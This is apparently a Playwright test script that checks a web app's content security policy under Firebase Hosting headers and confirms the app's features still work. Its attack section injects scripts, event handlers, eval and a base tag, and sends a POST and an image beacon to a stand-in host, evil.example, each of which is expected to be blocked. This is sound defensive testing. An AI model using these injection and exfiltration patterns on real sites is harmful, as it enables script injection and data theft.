// In-app check for roadmap 1.40: the content security policy stops what it should and
// nothing the app does. Serves a built dist/ to headless Chromium with the headers Firebase
// Hosting will send (firebase.json, read by live-headers.mjs).
//   policy  - every page carries it, and it allows no inline script or style, no eval and no
//             whole-web source
//   attacks - ten things an injected script or tag would try; each has to be refused. The
//             outside hosts are answered by stand-ins, so without a policy each one works
//   uses    - on a phone and a desktop: fonts, first tap, uploaded picture and video, camera,
//             the sequencer's timer, a Rack patch, a WAV and a video recording, and counting
//             after a yes. Each has to work, and the browser may report nothing refused
//   privacy - the page keeps its look and its button
// The other checks that load dist/ run under the same headers in `npm run check`.
//   node scripts/csp-check.mjs [distDir] [--config firebase.json]      (about 60 s)
// For the "before" numbers, give it a build and a firebase.json from before the policy.
import { createRequire } from 'node:module';
const { chromium } = createRequire(import.meta.url)('playwright');
import http from 'node:http';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { headersFor } from './live-headers.mjs';

const args = process.argv.slice(2), configAt = args.indexOf('--config');
const config = configAt >= 0 ? JSON.parse(fs.readFileSync(args[configAt + 1], 'utf8')) : undefined;
const dir = path.resolve(args.find((a, i) => !a.startsWith('--') && args[i - 1] !== '--config') || 'dist');
const types = { '.js': 'text/javascript', '.css': 'text/css', '.html': 'text/html', '.svg': 'image/svg+xml', '.png': 'image/png' };
const srv = http.createServer((q, s) => {
  let p = path.join(dir, decodeURIComponent(q.url.split('?')[0]));
  if (!fs.existsSync(p) || fs.statSync(p).isDirectory()) p = path.join(dir, 'index.html'); // as hosting does
  s.writeHead(200, { ...headersFor(q.url, config), 'content-type': types[path.extname(p)] || 'application/octet-stream' });
  fs.createReadStream(p).pipe(s);
}).listen(0);
const url = `http://localhost:${srv.address().port}/`;
const fails = [], need = (ok, what) => { if (!ok) fails.push(what); return ok; };

// ── The policy itself ──
const policyOf = async (p) => (await fetch(url + p)).headers.get('content-security-policy');
const policy = await policyOf(''), rules = new Map((policy ?? '').split(';').map(d => d.trim().split(/\s+/)).map(([k, ...v]) => [k, v]));
for (const p of ['privacy.html', 'any/other/path']) need(policy && await policyOf(p) === policy, `/${p} is served without the page's policy`);
const loose = [...rules].flatMap(([k, v]) => v.filter(x => /^'unsafe|^\*$|^https?:$|^http:/.test(x) || (x === 'data:' && k !== 'img-src')).map(x => `${k} ${x}`));
need(!loose.length, `the policy is loose: ${loose.join(', ')}`);
for (const k of ['default-src', 'base-uri', 'form-action', 'frame-ancestors']) need(rules.get(k)?.join() === "'none'", `${k} is ${rules.get(k)?.join(' ') ?? 'not set'}, not 'none'`);
console.log(`policy   ${policy ? `${rules.size} rules, ${loose.length} loose` : 'none'}`);

const b = await chromium.launch({ args: ['--autoplay-policy=no-user-gesture-required', '--use-fake-device-for-media-stream', '--use-fake-ui-for-media-stream'] });

// Google's hosts by stand-in. The script it loads sends its hit both ways the real one can.
const HIT = 'https://region1.google-analytics.com/g/collect?v=2';
const GTAG = `window.__hits = {}; fetch('${HIT}', { method: 'POST', mode: 'no-cors' }).then(() => { __hits.fetch = true; }, () => {});
  const i = new Image(); i.onload = () => { __hits.img = true; }; i.src = '${HIT}&i=1';`;
const DOT = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');
const open = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*' };
async function visitor(o) {
  const ctx = await b.newContext({ ...o, acceptDownloads: true }), refused = [], asked = [];
  await ctx.route(u => u.hostname !== 'localhost', r => {
    const to = new URL(r.request().url()); asked.push(to.hostname);
    if (r.request().method() === 'OPTIONS') return r.fulfill({ headers: open });
    if (to.hostname === 'www.googletagmanager.com') return r.fulfill({ contentType: 'text/javascript', body: GTAG });
    if (to.hostname === 'fonts.googleapis.com') return r.fulfill({ contentType: 'text/css', headers: open, body: "@font-face{font-family:Geist;src:url(https://fonts.gstatic.com/geist.woff2) format('woff2')}" });
    if (to.hostname === 'fonts.gstatic.com') return r.fulfill({ status: 404, headers: open });
    if (to.hostname === 'firebaseinstallations.googleapis.com') return r.fulfill({ headers: open, json: { name: 'x', fid: 'cccccccccccccccccccccc', refreshToken: 'r', authToken: { token: 't', expiresIn: '604800s' } } });
    if (to.hostname === 'firebase.googleapis.com') return r.fulfill({ headers: open, json: { measurementId: 'G-VM9HTQRLCE', appId: '1:893760100292:web:bf7dcd683e011768aaf691' } });
    if (to.pathname.endsWith('.js')) return r.fulfill({ contentType: 'text/javascript', body: 'window.__got.push("a script from another site")' });
    return r.fulfill({ contentType: 'image/gif', headers: open, body: DOT });
  });
  await ctx.exposeBinding('__refused', (_, v) => { refused.push(v); });
  await ctx.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', e => window.__refused(`${e.effectiveDirective} ${e.blockedURI} (${e.sourceFile?.split('/').pop()}:${e.lineNumber})`));
    window.__ticks = 0; window.__sound = { rack: 0, out: 0, n: 0 };
    const W = window.Worker; window.Worker = class extends W { constructor(...a) { super(...a); this.addEventListener('message', () => { window.__ticks++; }); } };
    const conn = AudioNode.prototype.connect, taps = new WeakSet();
    const tap = (node, key) => {
      const c = node.context, t = c.createScriptProcessor(4096, 2, 2), mute = c.createGain(); mute.gain.value = 0;
      t.onaudioprocess = e => { for (const v of e.inputBuffer.getChannelData(0)) window.__sound[key] = Math.max(window.__sound[key], Math.abs(v)); };
      conn.call(node, t); conn.call(t, mute); conn.call(mute, c.destination);
    };
    AudioNode.prototype.connect = function (d, ...a) {
      const r = conn.call(this, d, ...a);
      const key = this instanceof AudioWorkletNode ? 'rack' : d instanceof AudioDestinationNode ? 'out' : null;
      if (key && !taps.has(this) && this.numberOfOutputs) { taps.add(this); tap(this, key); }
      return r;
    };
  });
  const pg = await ctx.newPage(); pg.on('pageerror', e => fails.push(`page error: ${e.message.slice(0, 200)}`));
  await pg.goto(url, { waitUntil: 'load' });
  return { ctx, pg, refused, asked };
}
const click = (pg, sel, text) => pg.evaluate(([sel, text]) => {
  const e = [...document.querySelectorAll(sel)].find(e => !text || e.textContent.trim().startsWith(text)); e?.click(); return !!e;
}, [sel, text]);
const until = (pg, f, arg, timeout = 20000) => pg.waitForFunction(f, arg, { timeout, polling: 100 }).then(() => true, () => false);

// ── Attacks ──
{
  const { ctx, pg } = await visitor({});
  // Started from a timer: what Playwright runs itself is allowed eval whatever the policy says.
  await pg.evaluate(() => { window.__got = []; setTimeout(async () => {
    const got = w => window.__got.push(w), add = (tag, o) => document.body.appendChild(Object.assign(document.createElement(tag), o));
    add('script', { textContent: 'window.__got.push("a script written in the page")' });
    add('div', { innerHTML: '<img src="data:," onerror="window.__got.push(\'an event handler in a tag\')">' });
    add('a', { href: 'javascript:void window.__got.push("a javascript: link")' }).click();
    try { (0, eval)('window.__got.push("eval")'); } catch { /* refused */ }
    try { new Function('window.__got.push("new Function")')(); } catch { /* refused */ }
    add('script', { src: 'https://evil.example/x.js' });
    add('img', { src: 'https://evil.example/leak.gif?data=1', onload: () => got('a picture sent for from another site') });
    fetch('https://evil.example/leak', { method: 'POST', body: 'data' }).then(() => got('data sent to another site'), () => {});
    add('style', { textContent: 'body { outline: 7px solid red }' });
    if (getComputedStyle(document.body).outlineWidth === '7px') got('styles written in the page');
    const base = add('base', { href: 'https://evil.example/' });
    if (document.baseURI.includes('evil')) got('every link pointed at another site');
    base.remove();
  }, 0); });
  await pg.waitForTimeout(2500);
  const got = await pg.evaluate(() => window.__got);
  need(!got.length, `not refused: ${got.join(', ')}`);
  console.log(`attacks  ${10 - got.length} of 10 refused`);
  await ctx.close();
}

// ── What the app does ──
const fixture = f => fileURLToPath(new URL(`./fixtures/${f}`, import.meta.url));
await Promise.all(Object.entries({
  desktop: { viewport: { width: 1440, height: 900 } },
  phone: { viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true },
}).map(async ([name, o]) => {
  const { ctx, pg, refused, asked } = await visitor(o), did = {};
  const see = async (what, ok) => { did[what] = !!await ok; need(did[what], `${name}: ${what} does not work`); };
  const panel = async (title) => { await click(pg, `button[title="${title}"]`); await pg.waitForTimeout(700); };
  await pg.waitForSelector('footer');
  await see('fonts', pg.evaluate(() => document.fonts.load('16px Geist').catch(() => {})).then(() => asked.includes('fonts.googleapis.com') && asked.includes('fonts.gstatic.com')));
  await click(pg, '[data-testid="tap-to-play"]');
  await see('the first tap makes sound', until(pg, () => window.__sound.out > 0.001));
  await click(pg, '[data-testid="first-hints"] button[aria-label="Close the hints"]'); await pg.waitForTimeout(700);

  await click(pg, '[data-testid="consent"] button', 'Yes');
  await see('counting after a yes', until(pg, () => window.__hits?.fetch && window.__hits.img));
  need(asked.includes('firebaseinstallations.googleapis.com') && asked.includes('firebase.googleapis.com'), `${name}: Firebase was not asked (the check is broken)`);

  await panel('Optical Settings');
  const patch = name => pg.evaluate(n => {
    const s = [...document.querySelectorAll('select')].find(x => x.options[0]?.textContent.startsWith('Select a Patch'));
    Object.getOwnPropertyDescriptor(HTMLSelectElement.prototype, 'value').set.call(s, [...s.options].find(o => o.textContent.trim() === n).value);
    s.dispatchEvent(new Event('change', { bubbles: true }));
  }, name);
  await patch('Low Gate Garden'); await see('a Rack patch', until(pg, () => window.__sound.rack > 0.001));
  await pg.setInputFiles('#image-input-settings', path.resolve(import.meta.dirname, '../public/share-1.jpg'));
  await see('an uploaded picture', until(pg, () => { const i = document.querySelector('img[alt="Background"]'); return i?.src.startsWith('blob:') && i.naturalWidth === 1200; }));
  await pg.setInputFiles('#image-input-settings', fixture('tone-1000.webm'));
  await see('an uploaded video', until(pg, () => { const v = document.querySelector('video'); return v?.src.startsWith('blob:') && v.readyState >= 2 && v.videoWidth > 0; }));

  await panel('Optical Settings'); await panel('Sequencer Settings');
  await click(pg, 'button', 'Dreamy Arp'); await pg.waitForTimeout(300); await click(pg, 'button[title="Play"]');
  await pg.evaluate(() => { window.__ticks = 0; });
  await see("the sequencer's timer", until(pg, () => window.__ticks > 20));
  await panel('Sequencer Settings');

  await panel('Recording Settings');
  for (const [mode, magic] of [['Audio', 'RIFF'], ['Both', '\x1a\x45\xdf\xa3']]) {
    await click(pg, '.menu-panel button', mode); await pg.waitForTimeout(300);
    if (mode === 'Audio') await click(pg, '.menu-panel button', 'WAV');
    await pg.waitForTimeout(300);
    await see(`${mode === 'Audio' ? 'a WAV' : 'a video'} recording`, (async () => {
      const got = pg.waitForEvent('download', { timeout: 20000 }).catch(() => null);
      await click(pg, '.menu-panel button', 'Start Recording');
      if (!await until(pg, () => document.querySelector('button[title="Stop Recording"]'))) return false;
      await pg.waitForTimeout(2500); await click(pg, 'button[title="Stop Recording"]');
      const dl = await got; if (!dl || await dl.failure()) return false;
      const buf = fs.readFileSync(await dl.path());
      return buf.length > 20000 && buf.toString('latin1', 0, 4) === magic;
    })());
    await pg.waitForTimeout(500);
    if (!await pg.evaluate(() => [...document.querySelectorAll('.menu-panel button')].some(b => b.textContent.trim() === 'Start Recording'))) await panel('Recording Settings');
  }
  await click(pg, 'button[title="Close All Panels"]'); await pg.waitForTimeout(700); await panel('Optical Settings');
  need(await click(pg, 'p, span', 'Live Camera'), `${name}: no camera button found (the check is broken)`);
  await see('the camera', until(pg, () => { const v = document.querySelector('video'); return v?.srcObject && v.videoWidth > 0 && v.currentTime > 0; }));

  need(!refused.length, `${name}: the browser refused ${[...new Set(refused)].join('; ')}`);
  console.log(`${name.padEnd(8)} ${Object.values(did).filter(Boolean).length} of ${Object.keys(did).length} uses work, ${refused.length} refusals`);
  await ctx.close();
}));

// ── The privacy page ──
{
  const { ctx, pg, refused } = await visitor({ viewport: { width: 390, height: 844 } });
  await pg.goto(url + 'privacy.html');
  const look = await pg.evaluate(() => getComputedStyle(document.body).backgroundColor);
  await click(pg, '#change'); const state = await pg.evaluate(() => document.getElementById('state').textContent);
  need(look === 'rgb(10, 10, 11)', `the privacy page lost its look: background ${look}`);
  need(/are being counted/.test(state), `the privacy page's button does nothing: "${state}"`);
  need(!refused.length, `privacy page: the browser refused ${refused.join('; ')}`);
  console.log(`privacy  styled ${look === 'rgb(10, 10, 11)'}, button works ${/are being counted/.test(state)}, ${refused.length} refusals`);
  await ctx.close();
}

await b.close(); srv.close();
if (fails.length) { console.error(`FAIL (${fails.length})\n` + fails.join('\n')); process.exit(1); }
console.log('PASS');
